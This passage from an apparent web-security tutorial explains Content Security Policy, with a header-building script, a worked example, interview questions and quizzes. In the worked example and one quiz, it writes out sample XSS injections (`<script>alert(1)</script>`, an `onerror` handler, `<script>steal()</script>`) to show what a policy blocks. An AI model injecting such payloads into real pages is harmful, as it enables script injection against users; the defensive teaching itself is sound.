Documents created by the page inherit its policy where it makes sense: `about:blank` and `srcdoc` iframes and `blob:`/`data:` documents inherit the creator's policy, so you cannot escape CSP by writing markup into a fresh frame. Workers loaded from a URL get the policy delivered with the worker script's own response.

## Worked example: a policy for a server-rendered shop

Consider an Express app that server-renders pages, loads its bundle from its own origin, uses an analytics script from `https://cdn.analytics.example`, calls an API at `https://api.shop.example`, shows product images from a CDN, and must never be framed. The server builds the policy per response so it can include a fresh nonce:

```js title="build-csp.js"
// Build a header value from a plain object so each directive stays reviewable.
function buildCsp(policy) {
  return Object.entries(policy)
    .map(([directive, sources]) =>
      sources.length ? `${directive} ${sources.join(' ')}` : directive)
    .join('; ');
}

const nonce = 'rAnd0mBase64Value==';  // in a real server: new per response
const policy = {
  'default-src': ["'self'"],
  'script-src': [`'nonce-${nonce}'`, "'strict-dynamic'"],
  'object-src': ["'none'"],
  'base-uri': ["'none'"],
  'frame-ancestors': ["'none'"],
  'upgrade-insecure-requests': [],
};

console.log(buildCsp(policy));
```

```output
default-src 'self'; script-src 'nonce-rAnd0mBase64Value==' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; upgrade-insecure-requests
```

The nonce is fixed here so the output is reproducible; a real server generates it with `crypto.randomBytes(16).toString('base64')` inside the request handler, sets the header, and passes the same value to the template that renders `<script nonce="…">`. Walk through what this policy allows:

- The app bundle is loaded by a nonce-carrying `<script>` tag, so it runs. The analytics script is added by the bundle with `createElement('script')`, so under `'strict-dynamic'` it inherits trust; the analytics host does not need to be listed.
- Images, fonts, styles and API calls fall back to `default-src 'self'`. The product CDN and `https://api.shop.example` are **not** allowed yet, so the first deploy would break images and API calls. The fix is `img-src 'self' https://img.shop-cdn.example` and `connect-src 'self' https://api.shop.example`. Ship that version under Report-Only first and you would have seen those two violations in reports before any user noticed.
- An injected `<script>alert(1)</script>` from a comment has no nonce and is blocked; an injected `<img onerror>` handler is blocked because inline handlers are never allowed by a nonce; an injected `<base>` is blocked by `base-uri 'none'`.

## In real systems

Large sites publish their policies in response headers, and reading a few in DevTools (Network tab, response headers of the main document) is good practice. Several patterns recur:

- **Middleware sets the header.** Helmet (Express), Spring Security's `headers().contentSecurityPolicy(...)`, and Next.js middleware all generate the header centrally. Next.js documents a pattern where middleware generates a nonce, puts it in the CSP header and in a request header, and the framework applies it to its own scripts.
- **Different pages, different policies.** An admin area might enforce a strict policy while marketing pages with many third-party tags run a looser one, because the header is per response.
- **Policies pair with other headers.** CSP usually ships with `Strict-Transport-Security`, `X-Content-Type-Options: nosniff` and `Referrer-Policy`. See [[b3-security-headers]].
- **Trusted Types extend CSP to DOM XSS.** `require-trusted-types-for 'script'` makes dangerous sinks such as `innerHTML` reject plain strings, which catches DOM-based XSS that a source allowlist cannot see. It shipped first in Chromium-based browsers; check support for others. See [[b3-csp-deployment]].

## Trade-offs and alternatives

CSP's advantage is that it works **after** something else has failed: it turns many XSS bugs from "account takeover" into "a console error". It also centralises decisions (which hosts we depend on, who may frame us) into one reviewable header.

Its costs are real. Retrofitting it onto an app full of inline scripts and handlers is work. Third-party tags (ads, chat widgets, tag managers) load from shifting hosts and sometimes need `'unsafe-eval'` or inline styles. Nonces conflict with full-page caching. A wrong policy breaks the site, and the only symptom is a console message on the user's machine unless reporting is set up.

CSP is defence in depth, not a replacement for anything. **Output encoding and sanitisation** (with a library such as DOMPurify for user HTML) prevent the injection in the first place. **Subresource Integrity (SRI)** pins the exact content of a third-party file so a compromised CDN cannot swap it; CSP allows the host, SRI checks the bytes, and they complement each other. **Trusted Types** catch DOM sinks. **`HttpOnly` cookies** ([[b3-cookie-httponly]]) keep session tokens out of reach of any script that does run.

## Common mistakes

- **Treating the header's presence as protection.** `script-src 'self' 'unsafe-inline' 'unsafe-eval'` blocks almost no real XSS. Measure a policy by what an attacker with HTML injection can still do.
- **Forgetting that specific directives replace `default-src`.** Writing `img-src https://cdn.example` without `'self'` blocks your own images.
- **Assuming `default-src` covers framing, forms and `<base>`.** It does not; write `frame-ancestors`, `form-action` and `base-uri` explicitly.
- **Allowlisting a whole public CDN for scripts.** Any library or JSONP endpoint on it becomes an attacker gadget. Use nonces with `'strict-dynamic'`.
- **Reusing a nonce.** A static nonce baked into a template, or a cached HTML page with one nonce for everyone, is a public password.
- **Setting `frame-ancestors` in a meta tag.** It is ignored there; send it as a header.
- **Debugging a blocked `fetch` as a CORS or network problem.** Look for the CSP message in the console first.
- **Leaving Report-Only on forever.** It never blocks anything.

## Interview perspective

Interviewers use CSP to check whether you understand XSS defence beyond "escape input".

**"What is CSP and what does it protect against?"** A strong answer says it is a response header that restricts where a page may load resources from and whether inline code may run; its main purpose is mitigating XSS after an injection bug, and it also handles clickjacking (`frame-ancestors`) and mixed content (`upgrade-insecure-requests`). Then say it is defence in depth: output encoding is still the first line.

**"How do you allow one inline script safely?"** Nonce on the tag and in the header, fresh and random per response; or a SHA-256 hash of the exact script text for static content. Mention that a nonce or hash makes modern browsers ignore `'unsafe-inline'`.

**"Why is `'unsafe-inline'` bad?"** Because injected script is inline too, so allowing inline script allows the attack.

**"CSP vs CORS?"** CSP: the page restricts what it loads and runs. CORS: a server relaxes who may read its responses. Different owners, different directions.

Strong follow-up signals: knowing that host allowlists are often bypassable and that `'strict-dynamic'` with nonces is the current recommendation; knowing that `frame-ancestors` has no `default-src` fallback and does not work in meta tags; and describing a Report-Only rollout with report triage.

```quiz
Q: A policy is `default-src 'self'; img-src https://cdn.example.com`. Where may the page load images from?
- [ ] Its own origin and `https://cdn.example.com`
- [x] Only `https://cdn.example.com`
- [ ] Anywhere, because `img-src` overrides `default-src` with a wider list
- [ ] Only its own origin, because `default-src` takes priority
> A specific fetch directive replaces `default-src` for that resource type; it does not add to it. Since `'self'` is not in `img-src`, same-origin images are blocked. To allow both, write `img-src 'self' https://cdn.example.com`.
```

```quiz
Q: A page's policy is `script-src 'nonce-r4nd' 'unsafe-inline'`. An attacker injects `<script>steal()</script>` without a nonce. What happens in a current browser?
- [ ] It runs, because `'unsafe-inline'` allows inline scripts
- [x] It is blocked, because a nonce source makes the browser ignore `'unsafe-inline'`
- [ ] It runs only if the page is same-origin with the attacker
- [ ] The whole policy is rejected as contradictory and nothing is enforced
> Since CSP Level 2, the presence of a nonce or hash source causes `'unsafe-inline'` to be ignored. It is kept in strict policies only as a fallback for very old browsers that do not understand nonces. The policy is valid, not contradictory.
```

```quiz
Q: Your policy is `default-src 'self'`. Can another site embed your page in an iframe?
- [x] Yes, because `frame-ancestors` does not fall back to `default-src`
- [ ] No, because `default-src 'self'` limits framing to the same origin
- [ ] No, because CSP blocks all cross-origin iframes by default
- [ ] Only if it uses a `sandbox` attribute
> Only fetch directives inherit from `default-src`. `frame-ancestors` is a navigation directive with no fallback, so without it any page may frame yours. Add `frame-ancestors 'none'` or `'self'` as a header.
```

```quiz
Q: A `fetch('https://api.example.com/data')` fails with `TypeError: Failed to fetch`. The API sends correct CORS headers. What should you check first?
- [ ] Whether the API returns status 200
- [ ] Whether the request needs a CORS preflight
- [x] Whether the page's `connect-src` (or `default-src`) allows `https://api.example.com`
- [ ] Whether `img-src` allows the API host
> A CSP block on `connect-src` produces the same generic `TypeError` as a network or CORS failure; the console's CSP message tells them apart. Correct CORS headers do not matter if the page's own policy forbids sending the request.
```

## Practice

1. Open DevTools on three large sites you use and copy their `Content-Security-Policy` headers. For each, list which fetch directives fall back to `default-src`, whether `frame-ancestors` is set, and whether `script-src` relies on hosts or nonces.
2. Take a small HTML page with an inline `<script>`, an `onclick` attribute and a call to `setTimeout('…')`. Add `<meta http-equiv="Content-Security-Policy" content="script-src 'self'">` and record each console message. Then make the page work without `'unsafe-inline'` or `'unsafe-eval'`.
3. Compute the SHA-256 hash of an inline script with the program above, add it to a policy, then reformat the script's indentation and observe the block.
4. Write a policy for an app that uses Google Fonts (`fonts.googleapis.com` for CSS, `fonts.gstatic.com` for font files), a Sentry endpoint, a WebSocket server and Stripe's iframe-based card fields. Decide which directive each needs.

## Quick revision {#quick-revision}

- CSP is a response header (`Content-Security-Policy`) listing allowed sources per directive; the browser blocks the rest. Main purpose: mitigate XSS after injection.
- Directives are `name source source;`. Multiple policies are all enforced; a resource must pass every one. Duplicate directive in one policy: first wins.
- Fetch directives (`script-src`, `style-src`, `img-src`, `media-src`, `connect-src`, `font-src`, `frame-src`, `object-src`, `worker-src`) fall back to `default-src`; a present directive **replaces** it.
- `frame-ancestors`, `form-action`, `base-uri` have no fallback. `frame-ancestors`, `report-uri`, `sandbox` are ignored in meta tags; Report-Only cannot be a meta tag.
- `script-src` blocks inline scripts, inline handlers, `javascript:` URLs and `eval` unless `'unsafe-inline'`/`'unsafe-eval'`. Nonce or hash present → `'unsafe-inline'` ignored.
- Strict CSP: `script-src 'nonce-…' 'strict-dynamic'; object-src 'none'; base-uri 'none'`. Host allowlists are often bypassable (JSONP, old AngularJS).
- Nonce: ≥128-bit random, new per response, never in cached HTML. Hash: SHA-256 of exact script text, good for static content.
- `style-src`: CSS injection can leak data and redress UI; CSSOM assignments are not blocked, `style` attributes are.
- `img-src`/`media-src`: `data:` and `blob:` must be explicit; not a complete exfiltration barrier.
- `connect-src`: fetch, XHR, WebSocket, EventSource, sendBeacon. Blocked fetch → generic `TypeError`. Unrelated to CORS.
- `frame-ancestors 'none'|'self'|hosts`: clickjacking defence; replaces `X-Frame-Options`; checks all ancestors.
- Report-Only: reports, never blocks; use `report-uri` and `report-to` + `Reporting-Endpoints`; filter extension noise.

## Key takeaways {#key-takeaways}

- CSP limits the damage of an XSS bug by making the browser refuse code and resources the server did not approve; it complements, never replaces, output encoding.
- `script-src` is the heart of the policy, and its strength comes from refusing inline code; `'unsafe-inline'` in `script-src` undoes most of the benefit.
- Nonces (per-response secrets) and hashes (exact content digests) let you keep the inline scripts you need, and `'strict-dynamic'` lets approved scripts load their dependencies without fragile host lists.
- Only fetch directives fall back to `default-src`; `frame-ancestors`, `base-uri` and `form-action` must be written explicitly.
- `connect-src`, `img-src` and `style-src` reduce exfiltration and injection side channels, but a strict `script-src` is what stops XSS.
- Roll policies out with Report-Only, read the reports, and then enforce.
